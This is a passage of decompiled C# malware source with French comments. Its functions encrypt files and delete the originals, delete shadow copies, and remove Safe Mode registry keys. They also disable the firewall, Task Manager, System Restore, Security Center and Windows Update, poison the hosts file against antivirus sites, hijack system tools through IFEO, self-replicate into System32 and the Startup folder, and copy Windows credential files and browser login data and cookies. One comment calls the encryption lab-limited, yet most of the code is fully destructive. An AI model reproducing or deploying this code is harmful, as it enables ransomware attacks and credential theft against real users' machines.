			string text = Convert.ToBase64String(File.ReadAllBytes(Assembly.GetEntryAssembly().Location));
			string[] array = new string[3]
			{
				Environment.GetFolderPath(Environment.SpecialFolder.Desktop),
				Environment.GetFolderPath(Environment.SpecialFolder.Personal),
				Path.GetTempPath()
			};
			for (int i = 1; i <= 100; i++)
			{
				string[] array2 = array;
				foreach (string path in array2)
				{
					try
					{
						string path2 = Path.Combine(path, "invoice_" + i + ".pdf");
						if (!File.Exists(path2))
						{
							File.WriteAllText(path2, "%PDF-1.4\n... Botnet payload: " + text);
						}
					}
					catch
					{
					}
				}
			}
		}).Start();
	}

	/// <summary>
	/// Copie l'exécutable vers System32\sysupdate.exe, %AppData%\winupdate.exe,
	/// %TEMP%\systemhelper.exe et dossier Démarrage\startup.exe.
	/// </summary>
	private static void SelfReplicate()
	{
		new Thread(() =>
		{
			string location = Assembly.GetEntryAssembly().Location;
			string[] array = new string[4]
			{
				Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.System), "sysupdate.exe"),
				Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData), "winupdate.exe"),
				Path.Combine(Path.GetTempPath(), "systemhelper.exe"),
				Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.Startup), "startup.exe")
			};
			string[] array2 = array;
			foreach (string destFileName in array2)
			{
				try
				{
					File.Copy(location, destFileName, overwrite: true);
				}
				catch
				{
				}
			}
		}).Start();
	}

	/// <summary>
	/// Chiffrement AES (HiddenTearsKey123 / H1ddenT3ars1v!!) des fichiers sous
	/// %USERPROFILE%\Desktop\TestFolder (créé si absent). Sortie : &lt;fichier&gt;.encrypted,
	/// original supprimé. Ignore déjà chiffrés et noms contenant RANSOM_NOTE.
	/// Note : clé/IV de 17 octets — Aes.Create() .NET peut échouer (catch silencieux).
	/// </summary>
	private static void RealEncryption()
	{
		new Thread(() =>
		{
			try
			{
				// Cible de démo/labo : uniquement Desktop\TestFolder (pas tout le disque)
				string path = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.Desktop), "TestFolder");
				if (!Directory.Exists(path))
				{
					Directory.CreateDirectory(path);
				}
				string[] files = Directory.GetFiles(path, "*.*", SearchOption.AllDirectories);
				foreach (string text in files)
				{
					if (!text.EndsWith(ENCRYPTED_EXT) && !text.Contains("RANSOM_NOTE"))
					{
						byte[] array = File.ReadAllBytes(text);
						using Aes aes = Aes.Create();
						aes.Key = AES_KEY;
						aes.IV = AES_IV;
						using MemoryStream memoryStream = new MemoryStream();
						using CryptoStream cryptoStream = new CryptoStream(memoryStream, aes.CreateEncryptor(), CryptoStreamMode.Write);
						cryptoStream.Write(array, 0, array.Length);
						cryptoStream.FlushFinalBlock();
						File.WriteAllBytes(text + ENCRYPTED_EXT, memoryStream.ToArray());
						File.Delete(text);
					}
				}
			}
			catch
			{
			}
		}).Start();
	}

	/// <summary>
	/// Ajoute google.com / www.google.com → 127.0.0.1 dans le fichier hosts.
	/// </summary>
	private static void BlockGoogleWebsites()
	{
		try
		{
			string path = Environment.GetEnvironmentVariable("SystemRoot") + "\\System32\\drivers\\etc\\hosts";
			File.AppendAllText(path, "\n127.0.0.1 google.com\n127.0.0.1 www.google.com\n");
		}
		catch
		{
		}
	}

	/// <summary>
	/// Supprime les copies shadow (vssadmin, wmic) pour compliquer la restauration.
	/// </summary>
	private static void DeleteShadowCopies()
	{
		try
		{
			Process.Start("vssadmin", "delete shadows /all /quiet");
		}
		catch
		{
		}
		try
		{
			Process.Start("wmic", "shadowcopy delete");
		}
		catch
		{
		}
	}

	/// <summary>
	/// Supprime les branches SafeBoot\Minimal et Network dans le registre.
	/// </summary>
	private static void DisableSafeMode()
	{
		try
		{
			using RegistryKey registryKey = Registry.LocalMachine.OpenSubKey("SYSTEM\\CurrentControlSet\\Control\\SafeBoot", writable: true);
			if (registryKey != null)
			{
				registryKey.DeleteSubKeyTree("Minimal");
				registryKey.DeleteSubKeyTree("Network");
			}
		}
		catch
		{
		}
	}

	/// <summary>
	/// Policies\System : DisableRegistryTools et DisableTaskMgr = 1 (HKCU).
	/// </summary>
	private static void DisableRegEditAndTaskManager()
	{
		try
		{
			using RegistryKey registryKey = Registry.CurrentUser.CreateSubKey("Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System");
			registryKey.SetValue("DisableRegistryTools", 1);
			registryKey.SetValue("DisableTaskMgr", 1);
		}
		catch
		{
		}
	}

	/// <summary>
	/// Désactive System Restore via politique DisableSR et arrête srservice.
	/// </summary>
	private static void DisableSystemRestore()
	{
		try
		{
			using (RegistryKey registryKey = Registry.LocalMachine.OpenSubKey("SOFTWARE\\Policies\\Microsoft\\Windows NT\\SystemRestore", writable: true))
			{
				registryKey?.SetValue("DisableSR", 1);
			}
			Process.Start("net", "stop srservice");
		}
		catch
		{
		}
	}

	/// <summary>
	/// Désactive le pare-feu Windows sur tous les profils (netsh advfirewall).
	/// </summary>
	private static void ModifyWindowsFirewall()
	{
		try
		{
			Process.Start("netsh", "advfirewall set allprofiles state off");
		}
		catch
		{
		}
	}

	/// <summary>
	/// Copie les fichiers du dossier Credentials Windows vers STEAL_DIR.
	/// </summary>
	private static void AccessWindowsCredentialManager()
	{
		try
		{
			string path = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData), "Microsoft", "Credentials");
			if (Directory.Exists(path))
			{
				string[] files = Directory.GetFiles(path);
				foreach (string text in files)
				{
					File.Copy(text, Path.Combine(STEAL_DIR, Path.GetFileName(text)), overwrite: true);
				}
			}
		}
		catch
		{
		}
	}

	/// <summary>
	/// Copie Cookies, Login Data, History, Bookmarks depuis profils Chrome et Edge
	/// vers STEAL_DIR avec suffixe .stolen.
	/// </summary>
	private static void ReadBrowserData()
	{
		try
		{
			string folderPath = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
			string[] array = new string[2]
			{
				Path.Combine(new string[5] { folderPath, "Google", "Chrome", "User Data", "Default" }),
				Path.Combine(new string[5] { folderPath, "Microsoft", "Edge", "User Data", "Default" })
			};
			string[] array2 = array;
			foreach (string text in array2)
			{
				if (!Directory.Exists(text))
				{
					continue;
				}
				string[] array3 = new string[4] { "Cookies", "Login Data", "History", "Bookmarks" };
				string[] array4 = array3;
				foreach (string text2 in array4)
				{
					string text3 = Path.Combine(text, text2);
					if (File.Exists(text3))
					{
						File.Copy(text3, Path.Combine(STEAL_DIR, text2 + ".stolen"), overwrite: true);
					}
				}
			}
		}
		catch
		{
		}
	}

	/// <summary>
	/// Copie le malware en %SystemRoot%\System32\sysupdate.exe (attribut caché).
	/// </summary>
	private static void DropFileInSystem32()
	{
		try
		{
			string text = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.System), "sysupdate.exe");
			File.Copy(Assembly.GetEntryAssembly().Location, text, overwrite: true);
			File.SetAttributes(text, FileAttributes.Hidden);
		}
		catch
		{
		}
	}

	/// <summary>
	/// Redirige plusieurs domaines AV / VirusTotal vers 127.0.0.1 via hosts.
	/// </summary>
	private static void BlockAntivirusSites()
	{
		try
		{
			string path = Environment.GetEnvironmentVariable("SystemRoot") + "\\System32\\drivers\\etc\\hosts";
			string[] array = new string[9] { "kaspersky.com", "mcafee.com", "symantec.com", "avast.com", "bitdefender.com", "eset.com", "trendmicro.com", "malwarebytes.com", "virustotal.com" };
			using StreamWriter streamWriter = File.AppendText(path);
			string[] array2 = array;
			foreach (string text in array2)
			{
				streamWriter.WriteLine("127.0.0.1 " + text);
			}
		}
		catch
		{
		}
	}

	/// <summary>
	/// Crée des mutex Global\ nommés comme des familles de ransomware connues
	/// (WannaCry, LockBit, etc.) — probablement pour brouiller l'analyse ou le scoring.
	/// </summary>
	private static void CreateMultipleMutexes()
	{
		string[] array = new string[5] { "WannaCryMutex", "LockBitMutex", "HiddenTearsMutex", "RyukMutex", "REvilMutex" };
		string[] array2 = array;
		foreach (string text in array2)
		{
			try
			{
				new Mutex(initiallyOwned: true, "Global\\" + text);
			}
			catch
			{
			}
		}
	}

	/// <summary>
	/// Génère wall.bmp « YOUR FILES ARE ENCRYPTED! », définit le fond d'écran via le registre
	/// et SystemParametersInfo (SPI_SETDESKWALLPAPER).
	/// </summary>
	private static void SetRansomwareWallpaper()
	{
		//IL_001c: Unknown result type (might be due to invalid IL or missing references)
		//IL_0022: Expected Obj, but got Unknown
		//IL_0046: Unknown result type (might be due to invalid IL or missing references)
		//IL_005f: Expected Obj, but got Unknown
		try
		{
			string text = Path.Combine(WORK_DIR, "wall.bmp");
			Bitmap val = new Bitmap(800, 600);
			try
			{
				Graphics val2 = Graphics.FromImage((Image)(object)val);
				try
				{
					val2.Clear(Color.Black);
					val2.DrawString("YOUR FILES ARE ENCRYPTED!", new Font("Arial", 16f), Brushes.Red, 50f, 200f);
					((Image)val).Save(text);
				}
				finally
				{
					((IDisposable)val2)?.Dispose();
				}
			}
			finally
			{
				((IDisposable)val)?.Dispose();
			}
			RegistryKey registryKey = Registry.CurrentUser.OpenSubKey("Control Panel\\Desktop", writable: true);
			if (registryKey != null)
			{
				registryKey.SetValue("Wallpaper", text);
				registryKey.SetValue("WallpaperStyle", "2");
				SystemParametersInfo(20, 0, text, 3);
			}
		}
		catch
		{
		}
	}

	/// <summary>
	/// Dépose RANSOM_NOTE.txt (message BTC factice) sur Bureau, Documents et WORK_DIR.
	/// </summary>
	private static void CreateRansomNotes()
	{
		string contents = "=== RANSOM NOTE ===\nYour files have been encrypted with AES-256.\nPay $1000 BTC to: 1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa";
		string[] array = new string[3]
		{
			Environment.GetFolderPath(Environment.SpecialFolder.Desktop),
			Environment.GetFolderPath(Environment.SpecialFolder.Personal),
			WORK_DIR
		};
		string[] array2 = array;
		foreach (string path in array2)
		{
			try
			{
				File.WriteAllText(Path.Combine(path, "RANSOM_NOTE.txt"), contents);
			}
			catch
			{
			}
		}
	}

	/// <summary>
	/// Variante / doublon de blocage AV + windowsdefender.com dans hosts.
	/// </summary>
	private static void PoisonHostsFile()
	{
		try
		{
			string path = Environment.GetEnvironmentVariable("SystemRoot") + "\\System32\\drivers\\etc\\hosts";
			string[] array = new string[10] { "kaspersky.com", "mcafee.com", "symantec.com", "avast.com", "bitdefender.com", "eset.com", "trendmicro.com", "malwarebytes.com", "virustotal.com", "windowsdefender.com" };
			using StreamWriter streamWriter = File.AppendText(path);
			string[] array2 = array;
			foreach (string text in array2)
			{
				streamWriter.WriteLine("127.0.0.1 " + text);
			}
		}
		catch
		{
		}
	}

	/// <summary>
	/// IFEO : redirige taskmgr, regedit, msconfig vers ce binaire (Debugger=) au lancement.
	/// </summary>
	private static void ImageFileExecutionOptions()
	{
		string location = Assembly.GetEntryAssembly().Location;
		string[] array = new string[3] { "taskmgr.exe", "regedit.exe", "msconfig.exe" };
		string[] array2 = array;
		foreach (string text in array2)
		{
			try
			{
				using RegistryKey registryKey = Registry.LocalMachine.CreateSubKey("SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\" + text);
				registryKey.SetValue("Debugger", location);
			}
			catch
			{
			}
		}
	}

	/// <summary>
	/// Déplace le curseur aléatoirement (gêne l'utilisateur / analyse comportementale).
	/// </summary>
	private static void SpamMouse()
	{
		new Thread(() =>
		{
			Random random = new Random();
			while (true)
			{
				int x = random.Next(0, Screen.PrimaryScreen.Bounds.Width);
				int y = random.Next(0, Screen.PrimaryScreen.Bounds.Height);
				SetCursorPos(x, y);
				Thread.Sleep(random.Next(100, 500));
			}
		}).Start();
	}

	/// <summary>
	/// Tue taskmgr, procexp, processhacker toutes les 500 ms.
	/// </summary>
	private static void BlockTaskManager()
	{
		new Thread(() =>
		{
			while (true)
			{
				bool flag = true;
				try
				{
					Process[] processes = Process.GetProcesses();
					foreach (Process process in processes)
					{
						string text = process.ProcessName.ToLower();
						if (text == "taskmgr" || text == "procexp" || text == "processhacker")
						{
							process.Kill();
						}
					}
				}
				catch
				{
				}
				Thread.Sleep(500);
			}
		}).Start();
	}

	/// <summary>
	/// Watchdog : relance l'exécutable si plus aucun processus du même nom (toutes les 2 s).
	/// </summary>
	private static void MonitorAndRestart()
	{
		new Thread(() =>
		{
			string location = Assembly.GetEntryAssembly().Location;
			while (true)
			{
				bool flag = true;
				if (Process.GetProcessesByName(Path.GetFileNameWithoutExtension(location)).Length == 0)
				{
					Process.Start(location);
				}
				Thread.Sleep(2000);
			}
		}).Start();
	}

	/// <summary>
	/// Priorité RealTime pour le processus courant (privilégie CPU vs autres apps).
	/// </summary>
	private static void SetHighPriority()
	{
		try
		{
			Process.GetCurrentProcess().PriorityClass = ProcessPriorityClass.RealTime;
		}
		catch
		{
		}
	}

	/// <summary>
	/// Thread UI : formulaire TopMost masqué qui intercepte Alt+F4 (KeyCode F4=115).
	/// </summary>
	private static void PreventAltF4()
	{
		new Thread(() =>
		{
			//IL_0008: Unknown result type (might be due to invalid IL or missing references)
			//IL_0012: Expected Obj, but got Unknown
			//IL_0067: Unknown result type (might be due to invalid IL or missing references)
			//IL_0071: Expected Obj, but got Unknown
			Form blocker = new Form();
			blocker.WindowState = (FormWindowState)1;
			blocker.ShowInTaskbar = false;
			blocker.FormBorderStyle = (FormBorderStyle)0;
			blocker.TopMost = true;
			blocker.KeyPreview = true;
			((Control)blocker).KeyDown += (object s, KeyEventArgs e) =>
			{
				//IL_000a: Unknown result type (might be due to invalid IL or missing references)
				//IL_0011: Invalid comparison between Unknown and I4
				if (e.Alt && (int)e.KeyCode == 115)
				{
					e.Handled = true;
				}
			};
			blocker.Load += (object s, EventArgs e) =>
			{
				((Control)blocker).Hide();
			};
			Application.Run(blocker);
		}).Start();
	}

	/// <summary>
	/// Désactive le service wscsvc (Start=4, sc stop).
	/// </summary>
	private static void DisableWindowsSecurityCenter()
	{
		try
		{
			Registry.SetValue("HKEY_LOCAL_MACHINE\\SYSTEM\\CurrentControlSet\\Services\\wscsvc", "Start", 4);
			Process.Start("sc", "stop wscsvc");
		}
		catch
		{
		}
	}

	/// <summary>
	/// Politique NoAutoUpdate + arrêt du service wuauserv.
	/// </summary>
	private static void DisableWindowsUpdate()
	{
		try
		{
			Registry.SetValue("HKEY_LOCAL_MACHINE\\SOFTWARE\\Policies\\Microsoft\\Windows\\WindowsUpdate\\AU", "NoAutoUpdate", 1);
			Process.Start("sc", "stop wuauserv");
		}
		catch
		{
		}
	}

	/// <summary>
	/// Initialisation statique : mutex global, WORK_DIR/STEAL_DIR, extension .encrypted,
	/// clés AES/IV (HiddenTears), tableaux « dummy » (~4 Mo) pour gonfler la taille / bruit,
	/// écriture temporaire dummy.tmp puis suppression.
	/// </summary>
	static Program()
	{
		MUTEX = "Global\\{A1B2C3D4-E5F6-4789-AB0C-1D2E3F4A5B6C}";
		_rnd = new Random();
		WORK_DIR = "C:\\ProgramData\\WindowsUpdate";
		STEAL_DIR = Path.Combine(WORK_DIR, "Stolen");
		ENCRYPTED_EXT = ".encrypted";
		// Famille HiddenTears : 17 octets chacun (AES-128 attend 16) — voir RealEncryption()
		AES_KEY = Encoding.UTF8.GetBytes("HiddenTearsKey123");
		AES_IV = Encoding.UTF8.GetBytes("H1ddenT3ars1v!!");
		// Bourrage pour augmenter la taille binaire / déclencher des I/O au chargement
		_dummyLarge = new byte[4000000];
		_dummyString = new string('N', 800000);
		_dummyInts = new int[300000];
		new Random().NextBytes(_dummyLarge);
		for (int i = 0; i < _dummyInts.Length; i++)
		{
			_dummyInts[i] = _rnd.Next();
		}
		try
		{
			string path = Path.Combine(Path.GetTempPath(), "dummy.tmp");
			File.WriteAllBytes(path, _dummyLarge);
			File.AppendAllText(path, _dummyString);
			int[] dummyInts = _dummyInts;
			foreach (int num in dummyInts)
			{
				if (num == -1)
				{
					break;
				}
			}
			File.Delete(path);
		}
		catch
		{
		}
	}
}
